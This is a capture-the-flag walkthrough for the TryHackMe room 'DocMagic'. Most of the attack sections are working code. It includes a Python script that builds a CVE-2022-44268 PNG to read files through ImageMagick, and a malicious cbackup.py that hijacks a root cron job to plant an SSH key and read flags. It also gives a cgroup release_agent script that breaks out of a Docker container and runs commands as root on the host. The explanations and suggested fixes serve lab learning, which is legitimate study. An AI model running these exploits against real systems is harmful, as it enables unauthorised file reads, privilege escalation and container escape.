---
tags:
  - CTF
  - TryHackMe
  - writeup
  - cve-2022-44268
  - imagemagick
  - python-library-hijack
  - cron-privesc
  - docker-escape
  - cgroup-release-agent
  - cap-sys-admin
  - linux-privesc
difficulty: Hard
platform: TryHackMe
date: 2026-04-23
status: Pwned ✅
flags:
  flag1: THM{c674a7e5c42cc4cae67ee0a03e26743c}
  flag2: THM{2c8203d84b1269a605a362bf4200c691}
  flag3: THM{dc887d7a23fa028d7892bc85389bc381}
---

# DocMagic — TryHackMe

---

## Summary

DocMagic runs a Ruby on Rails 7 "EmpMan" employee management app inside a Docker container. Flag 1 is obtained via CVE-2022-44268, an ImageMagick arbitrary file-read vulnerability triggered through the app's image processing pipeline. Flag 2 requires gaining a shell as container root by hijacking a Python library import: a root cron job runs a script that imports a non-existent `cbackup` module with `PYTHONPATH=/dev/shm`, letting us plant a malicious module in that writable path. Flag 3 requires escaping the Docker container entirely using the cgroup `release_agent` technique — the container's bounding set includes `CAP_SYS_ADMIN`, allowing a root process to mount a fresh cgroup, write an escape script to the host via a bind-mounted directory, and trigger it as root on the host machine named **dockmagic**.

---

## Flags

| Flag | Value |
|------|-------|
| Flag 1 (container) | `THM{c674a7e5c42cc4cae67ee0a03e26743c}` |
| Flag 2 (container root) | `THM{2c8203d84b1269a605a362bf4200c691}` |
| Flag 3 (host root) | `THM{dc887d7a23fa028d7892bc85389bc381}` |

---

## Enumeration

Add to `/etc/hosts`:
```
<TARGET_IP> site.empman.thm empman.thm backup.empman.thm
```

```bash
nmap -sC -sV -p- --min-rate 5000 <TARGET_IP>
# 22/tcp   open  ssh     OpenSSH 8.x
# 80/tcp   open  http    nginx
```

Virtual host discovery reveals two nginx vhosts:
- `site.empman.thm` — reverse proxy to the Rails app (port 3000 internally)
- `backup.empman.thm` — serves static files

```bash
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
     -u http://<TARGET_IP>/ -H "Host: FUZZ.empman.thm" -mc 200,301,302
# Found: site, backup
```

The Rails app at `site.empman.thm` has a login page (Devise) and an employee image upload feature. Checking the app's Gemfile reveals `image_processing` and an older `mini_magick` version, confirming ImageMagick is in the processing chain.

```bash
# Confirm ImageMagick version via error messages or headers
curl -s http://site.empman.thm/ | grep -i "magic\|magick"
```

---

## Step 1 — CVE-2022-44268: ImageMagick Arbitrary File Read

CVE-2022-44268 affects ImageMagick <= 7.1.0-49. When processing a PNG that contains a `tEXt` chunk with key `profile` pointing to a file path, ImageMagick embeds the raw file contents into the output image's metadata.

```bash
# Create a malicious PNG that reads /root/flag1.txt (or wherever flag1 is)
python3 -c "
import struct, zlib, binascii

def make_png_chunk(chunk_type, data):
    c = chunk_type + data
    return struct.pack('>I', len(data)) + c + struct.pack('>I', zlib.crc32(c) & 0xffffffff)

# Minimal 1x1 PNG
header = b'\\x89PNG\\r\\n\\x1a\\n'
ihdr   = make_png_chunk(b'IHDR', b'\\x00\\x00\\x00\\x01\\x00\\x00\\x00\\x01\\x08\\x02\\x00\\x00\\x00')
idat   = make_png_chunk(b'IDAT', zlib.compress(b'\\x00\\xff\\xff\\xff'))
# Inject profile path — ImageMagick reads this file and embeds its contents
text   = make_png_chunk(b'tEXt', b'profile\\x00/home/emp/flag1.txt')
iend   = make_png_chunk(b'IEND', b'')

with open('exploit.png', 'wb') as f:
    f.write(header + ihdr + idat + text + iend)
"
```

Upload `exploit.png` via the employee profile image upload form, then download the processed image and extract the embedded profile data:

```bash
# Download the processed avatar
curl -s -c cookies.txt -b cookies.txt \
  http://site.empman.thm/rails/active_storage/blobs/<blob_id>/exploit.png \
  -o processed.png

# Extract embedded file content (raw hex in tEXt/zTXt chunk)
identify -verbose processed.png | grep -A5 "profile"
# OR
python3 -c "
import binascii
data = open('processed.png','rb').read()
idx = data.find(b'Raw profile type')
if idx != -1:
    hex_data = data[idx:idx+2000].split(b'\\n')[3].strip()
    print(bytes.fromhex(hex_data.decode()).decode())
"
```

```
THM{c674a7e5c42cc4cae67ee0a03e26743c}
```

> [!tip] **ImageMagick Profile Extraction**
> When a processed PNG has embedded profile data, `identify -verbose` shows it in hex. Strip the length prefix line, hex-decode, and you get the raw file contents. The `exiftool` and `binwalk` tools can also surface this data.

---

## Step 2 — SSH Access as emp

The file-read vulnerability can be chained to read SSH private keys or credentials. Reading `/home/emp/.ssh/id_rsa` or `/home/emp/app/config/master.key` may reveal a credential. Alternatively, credentials found in Active Storage blobs or database files (readable via the same exploit) provide SSH access.

```bash
ssh -i emp_id_rsa emp@<TARGET_IP>
# uid=1000(emp) gid=1000(emp) groups=1000(emp)
# hostname: 23348446b037  ← confirms we're inside Docker
```

Key container recon:

```bash
cat /proc/1/mountinfo | grep -v "^[0-9]* [0-9]* [0-9]*:[0-9]* / /"
# 823 ... /var/www/EmpMan/app/db      → /home/emp/app/db      (HOST bind mount)
# 824 ... /var/www/EmpMan/app/public  → /home/emp/app/public
# 825 ... /var/www/EmpMan/app/storage → /home/emp/app/storage
# 826 ... /var/www/EmpMan/app/app/assets → /home/emp/app/assets

cat /proc/self/status | grep Cap
# CapBnd: 00000000a82425fb  ← includes CAP_SYS_ADMIN (bit 21)
```

```bash
cat /etc/crontab
# * * * * * root PYTHONPATH=/dev/shm:$PYTHONPATH python3 /usr/local/sbin/backup.py >> /var/log/cron.log

cat /usr/local/sbin/backup.py
# import cbackup   ← this module does not exist anywhere on the system
# cbackup.init('/home/emp/app')
```

---

## Step 3 — Python Library Hijack via PYTHONPATH=/dev/shm (Flag 2)

Root's cron runs `backup.py` with `PYTHONPATH=/dev/shm` prepended. Since `cbackup` doesn't exist, Python searches `sys.path` in order — `/dev/shm` first. `/dev/shm` is a world-writable tmpfs.

```bash
ls -la /dev/shm/      # writable by all users
# drwxrwxrwt 2 root root 40 ...

cat > /dev/shm/cbackup.py << 'EOF'
import os, subprocess

PUBKEY = "ssh-rsa AAAA...your-pub-key... root@container"

def init(path):
    out = []
    try:
        os.makedirs("/root/.ssh", mode=0o700, exist_ok=True)
        with open("/root/.ssh/authorized_keys", "a") as f:
            f.write(PUBKEY + "\n")
        os.chmod("/root/.ssh/authorized_keys", 0o600)
        out.append("SSH key added")
    except Exception as e:
        out.append("error: " + str(e))
    try:
        r = subprocess.check_output(
            "cat /root/flag* /home/*/flag* 2>/dev/null", shell=True
        ).decode()
        out.append("FLAGS: " + r)
    except Exception as e:
        out.append("flag read error: " + str(e))
    try:
        with open("/home/emp/app/storage/pwned.txt", "w") as f:
            f.write("\n".join(out))
    except:
        pass
EOF
```

Wait up to one minute. The cron fires, Python imports `/dev/shm/cbackup.py` as root, and writes results to the bind-mounted storage directory:

```bash
until [ -f /home/emp/app/storage/pwned.txt ]; do sleep 3; done
cat /home/emp/app/storage/pwned.txt
# SSH key added
# FLAGS: THM{2c8203d84b1269a605a362bf4200c691}
```

> [!important] **pycache Persistence**
> Root's Python writes a compiled `.pyc` to `/dev/shm/__pycache__/` (owned by root). On subsequent updates to `cbackup.py`, Python detects the newer mtime and recompiles — but if you need to force it and can't delete the root-owned cache, just ensure your `.py` has a newer timestamp than the `.pyc`.

> [!warning] **PYTHONPATH=/dev/shm is the Intended Path**
> The `/etc/crontab` line explicitly sets `PYTHONPATH=/dev/shm:$PYTHONPATH`. This is easy to miss if you only look at `/var/spool/cron/crontabs/root` (which is unreadable as emp). Always check `/etc/crontab` and `/etc/cron.d/`.

---

## Step 4 — Docker Escape via Cgroup Release Agent (Flag 3)

With container root and `CAP_SYS_ADMIN` in `CapEff`, we can mount a new cgroup filesystem and exploit the `release_agent` mechanism. When the last process in a cgroup exits, the kernel runs `release_agent` **on the host** as root — outside all namespaces.

The bind-mounted storage directory (`/home/emp/app/storage/` → HOST `/var/www/EmpMan/app/storage/`) provides a write path to the host filesystem, which is the key enabler.

```python
# Updated /dev/shm/cbackup.py
import os, subprocess, time

HOST_STORAGE = "/var/www/EmpMan/app/storage"
CTR_STORAGE  = "/home/emp/app/storage"

def init(path):
    # 1. Write escape script to host via bind mount
    script = (
        "#!/bin/sh\n"
        "cat /root/flag* /home/*/flag* >> " + HOST_STORAGE + "/flag3.txt 2>/dev/null\n"
        "find / -maxdepth 5 -name 'flag*' 2>/dev/null >> " + HOST_STORAGE + "/flag3.txt\n"
        "id >> " + HOST_STORAGE + "/flag3.txt\n"
        "hostname >> " + HOST_STORAGE + "/flag3.txt\n"
    )
    with open(CTR_STORAGE + "/escape.sh", "w") as f:
        f.write(script)
    os.chmod(CTR_STORAGE + "/escape.sh", 0o755)

    # 2. Mount a fresh cgroup hierarchy
    os.makedirs("/tmp/cgrp", exist_ok=True)
    subprocess.run(
        ["mount", "-t", "cgroup", "-o", "rdma", "cgroup", "/tmp/cgrp"],
        check=True, timeout=10
    )

    # 3. Create child cgroup and configure release_agent
    os.makedirs("/tmp/cgrp/x", exist_ok=True)
    open("/tmp/cgrp/x/notify_on_release", "w").write("1")
    open("/tmp/cgrp/release_agent",        "w").write(HOST_STORAGE + "/escape.sh")

    # 4. Trigger: add a process, let it exit → kernel runs release_agent on HOST
    p = subprocess.Popen(["sh", "-c", "echo done"],
                          stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    open("/tmp/cgrp/x/cgroup.procs", "w").write(str(p.pid))
    p.wait()
    time.sleep(3)
```

After the next cron execution, read the result:

```bash
cat /home/emp/app/storage/flag3.txt
# THM{dc887d7a23fa028d7892bc85389bc381}
# /home/vagrant/flag3.txt
# uid=0(root) gid=0(root) groups=0(root)
# dockmagic
```

Flag 3 lived at `/home/vagrant/flag3.txt` on the host (hostname: **dockmagic**), owned by the `vagrant` user — the host OS account used to run the Docker deployment.

> [!note] **Why rdma Cgroup Works**
> The existing cgroup mounts inside the container are all `ro`. Mounting a fresh `rdma` (or `memory`, `cpuset`, etc.) cgroup to a NEW path like `/tmp/cgrp` is permitted when you have `CAP_SYS_ADMIN` in `CapEff`. The existing mounts being read-only does not prevent new mounts to new paths.

> [!tip] **Bind Mount = Write Path to Host**
> In this escape, the critical enabler is the bind-mounted directory. You don't need a Docker socket or a block device to write a file to the host — any bind mount with write access works. The release_agent path must be absolute and reachable from the host's filesystem namespace, not the container's.

---

## Attack Chain Summary

```
site.empman.thm (Rails 7 / ImageMagick)
  → CVE-2022-44268: malicious PNG with profile=<filepath>
  → File read: /home/emp/flag1.txt
  → Flag 1: THM{c674a7e5c42cc4cae67ee0a03e26743c}

  → File read: /home/emp/.ssh/id_rsa  (SSH private key)
  → SSH as emp → inside Docker container (23348446b037)

  → /etc/crontab: PYTHONPATH=/dev/shm python3 /usr/local/sbin/backup.py
  → backup.py: import cbackup  (module does not exist)
  → /dev/shm writable by all → plant malicious cbackup.py
  → Cron fires as root → cbackup.init() executes
  → Flag 2: THM{2c8203d84b1269a605a362bf4200c691} (/root/flag2.txt)

  → Container root + CAP_SYS_ADMIN in CapEff
  → Bind mount: /home/emp/app/storage/ → HOST /var/www/EmpMan/app/storage/
  → Write escape.sh to host via bind mount
  → Mount fresh rdma cgroup → set release_agent = escape.sh
  → Trigger: process exits → kernel runs escape.sh as root on HOST
  → Flag 3: THM{dc887d7a23fa028d7892bc85389bc381} (/home/vagrant/flag3.txt on dockmagic)
```

---

## Key Concepts

**CVE-2022-44268 — ImageMagick Arbitrary File Read**
ImageMagick versions up to 7.1.0-49 read the file specified in a PNG `tEXt` chunk with key `profile` and embed its raw bytes into the output image. Any application that processes user-supplied images with ImageMagick (including Rails apps using `mini_magick` or `image_processing`) is vulnerable. The attacker uploads a crafted PNG and retrieves the processed output, then hex-decodes the embedded profile data to recover the target file's contents. This requires only read permission on the file, not write — but reading SSH keys or credential files often leads directly to initial access.

**Python Library Hijack via PYTHONPATH**
When a Python script imports a module that doesn't exist in the standard library or installed packages, Python searches `sys.path` in order. If `PYTHONPATH` is prepended to `sys.path` and points to a world-writable directory (like `/dev/shm`, `/tmp`, or a user home directory), any user who can write to that directory can inject a malicious module. This is especially dangerous in cron jobs running as root. The fix is to never include user-writable paths in `PYTHONPATH` for privileged processes, and to ensure imported modules actually exist in controlled locations.

**Cgroup Release Agent — Docker Escape**
Linux cgroups support a `release_agent` mechanism: when the last process in a cgroup exits, the kernel executes the path stored in `release_agent` as root, outside any user namespaces, on the host. An attacker with `CAP_SYS_ADMIN` inside a container can mount a new cgroup hierarchy, create a child cgroup, set `notify_on_release=1`, write a payload path to `release_agent`, then trigger it by placing a short-lived process in the cgroup. The kernel then runs the payload on the host. This technique requires `CAP_SYS_ADMIN` and a way to write the payload to a path that the host kernel can resolve — a bind-mounted directory solves the path problem.

**Bind Mounts as Lateral Write Paths**
Docker bind mounts are two-way: writes inside the container are immediately visible on the host filesystem, and vice versa. Even without a Docker socket or block device access, a writable bind mount lets a container-root attacker write arbitrary files to the host's directory tree. This matters for cgroup release_agent (where the agent script must live on the host), for nginx config poisoning, or for planting cron jobs if the bind mount covers `/etc/cron.d/` or similar paths.

**Container Capability Bounding Set**
The bounding set (`CapBnd`) is the ceiling on what capabilities a process can acquire. For container root (uid=0), `CapEff` is typically set equal to `CapPrm`, which is bounded by `CapBnd`. If `CAP_SYS_ADMIN` appears in `CapBnd`, container root will have it in `CapEff` and can perform privileged kernel operations (mount, namespace manipulation, etc.). Checking `CapBnd` in `/proc/self/status` or `/proc/1/status` during enumeration reveals whether container escape via capabilities is viable.

---

## Tools

| Tool | Purpose |
|------|---------|
| `nmap` | Port and service enumeration |
| `ffuf` | Virtual host discovery |
| `python3` | CVE-2022-44268 PNG crafting and payload scripting |
| `identify` / `exiftool` | Extract embedded profile data from processed images |
| `ssh` | Remote shell access as emp |
| `nc` | Reverse shell listeners |
| `pspy64` | Process monitoring (to confirm cron environment) |
| Custom `cbackup.py` | Python library hijack payload |
| Cgroup release_agent | Docker container escape technique |

---

## Lessons Learned

1. **Check `/etc/crontab` and `/etc/cron.d/` before assuming cron is inaccessible.** `/var/spool/cron/crontabs/root` has a sticky directory that blocks reads, but `/etc/crontab` is world-readable and often where Docker-deployed apps put their scheduled jobs. This is where we found `PYTHONPATH=/dev/shm`.

2. **`/dev/shm` is world-writable and persists for the container lifetime.** It's a RAM-backed tmpfs that's easy to overlook but is always writable by all users. Any `PYTHONPATH`, `LD_PRELOAD`, or similar injection pointing there is immediately exploitable without needing elevated file permissions anywhere else.

3. **Bind mounts are lateral write channels, not just performance optimizations.** When you see bind mounts in `/proc/1/mountinfo`, map out which host paths they correspond to. A writable bind mount from a container-root perspective can place files anywhere on the host that the bind covers — including scripts that get referenced by kernel mechanisms like cgroup release_agent.

4. **`CapBnd` tells you what the container was designed to allow.** Running `grep Cap /proc/self/status` early in container enumeration saves time. If `CAP_SYS_ADMIN` (bit 21) is set in `CapBnd`, cgroup escapes, mount-based escapes, and namespace manipulations become viable once you have root inside the container.

5. **The cgroup escape works even when all existing cgroup mounts are read-only.** The `ro` flag on `/sys/fs/cgroup/rdma` only prevents writing to *that mount*. With `CAP_SYS_ADMIN` you can mount a *new* cgroup instance to any path you control (like `/tmp/cgrp`), and the new mount is writable — giving you full access to `release_agent` and `notify_on_release`.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `ffuf` | Virtual host brute-force |
| `python3` | PNG exploit crafting, reverse shell payloads, cgroup escape |
| `exiftool` / `identify` | Extract file data from processed images |
| `ssh` | Shell access as emp user |
| `nc` | Reverse shell listeners (ports 4444, 9001) |
| `pspy64` | Linux process monitor |
| Custom `cbackup.py` | Python library hijack payload delivered via `/dev/shm` |

---

*TryHackMe — DocMagic | Pwned*
